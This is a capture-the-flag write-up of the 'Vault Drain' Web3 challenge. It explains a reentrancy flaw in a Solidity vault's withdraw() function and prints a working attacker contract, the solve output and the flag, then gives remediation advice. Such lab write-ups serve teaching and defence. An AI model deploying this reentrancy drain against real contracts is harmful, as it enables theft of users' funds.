# Vault Drain — Writeup

- **Event:** BlackHatIndia CTF
- **Category:** Web3 and Blockchain
- **Difficulty:** Easy (150 pts)
- **Flag:** `BlackHatIndia{r3_3nt3r3d_th3_v4ult_b3f0r3_th3_b4l4nc3_h1t_z3r0_4621c7bf}`

## Scenario

Corvid Savings launched an on-chain savings pool: anyone can `deposit()` ETH and
`withdraw()` their whole balance at any time. Three early customers parked 10 ETH in it.
Start a private instance to get your own chain, an RPC URL, a funded player key (2 ETH),
and the Setup / Vault addresses. The challenge is solved once the vault holds 0 ETH;
then `GET /flag?instance=ID` releases the flag.

## The bug: reentrancy (violates checks-effects-interactions)

`Vault.withdraw()` sends ETH **before** zeroing the caller's balance:

```solidity
function withdraw() external {
    uint256 amount = balances[msg.sender];
    require(amount > 0, "no balance");

    // Pay out first so smart-contract wallets get their ETH right away...
    (bool ok, ) = msg.sender.call{value: amount}("");
    require(ok, "transfer failed");

    // ...then clear the balance.
    balances[msg.sender] = 0;
    emit Withdrawal(msg.sender, amount);
}
```

A contract whose `receive()` re-enters `withdraw()` keeps withdrawing against a balance
that has not been cleared yet. One small deposit drains the entire pool.

`Setup.isSolved()` returns `address(vault).balance == 0`.

## Exploit

Attacker contract logic:

- `attack()` (kickoff): `vault.deposit{value: 1 ether}()`, then `vault.withdraw()`.
- `receive()` (reentrant callback from the vault's `call`): while
  `address(vault).balance >= 1 ether`, call `vault.withdraw()` again.

With a 1 ETH deposit the vault holds exactly 11 ETH, an even multiple of the 1-ETH
per-withdraw unit, so it drains cleanly to 0. The drained ETH stays in the attacker
contract, which is fine — `isSolved()` only checks that the vault is empty.

Equivalent Solidity:

```solidity
interface IVault { function deposit() external payable; function withdraw() external; }
contract Attacker {
    IVault vault;
    constructor(address v){ vault = IVault(v); }
    function attack() external payable {
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }
    receive() external payable {
        if (address(vault).balance >= 1 ether) vault.withdraw();
    }
}
```

## Toolchain notes (no Foundry / solc available)

- The `curl | bash` Foundry install was blocked, and `py-solc-x` on macOS arm64 builds
  solc from source (hung). So the compiler was skipped entirely: the attacker was
  **hand-assembled as EVM bytecode** and deployed via raw signed transactions using
  `eth-account` / `web3` against the JSON-RPC proxy URL.
- Runtime design: branch on `caller == vault`.
  - `caller != vault` (kickoff): `deposit{value: callvalue}` then `withdraw`.
  - `caller == vault` (reentrant): if `vault.balance >= 1e18`, `withdraw` again; else stop.
- **Gotcha that cost a run:** `estimate_gas` cannot account for the reentrancy depth and
  set a ~68k gas limit, so the first attempt only deposited (vault 10 -> 11) and the
  `withdraw` recursion ran out of gas; the failure was swallowed by the ignored `CALL`
  result. Fix: set an explicit high gas limit (3,000,000) on the kickoff transaction.

## Result

```
player ... bal 2.0  vault 10.0  chain 31337
attacker deployed, deploy status 1
attack status 1  gasUsed 139311  logs 12
VAULT after: 0.0 ETH ; attacker: 11.0 ETH
isSolved raw: 0x...0001
FLAG: BlackHatIndia{r3_3nt3r3d_th3_v4ult_b3f0r3_th3_b4l4nc3_h1t_z3r0_4621c7bf}
```

## Root cause & remediation

- **Checks-Effects-Interactions.** Update state before external calls: set
  `balances[msg.sender] = 0;` **before** the `call{value: amount}`.
- **Reentrancy guard.** Add a `nonReentrant` mutex (e.g. OpenZeppelin `ReentrancyGuard`).
- **Pull over push / don't trust "instant payout".** Sending ETH ahead of the state
  update specifically to pay smart-contract wallets "instantly" is exactly what enables
  the drain.
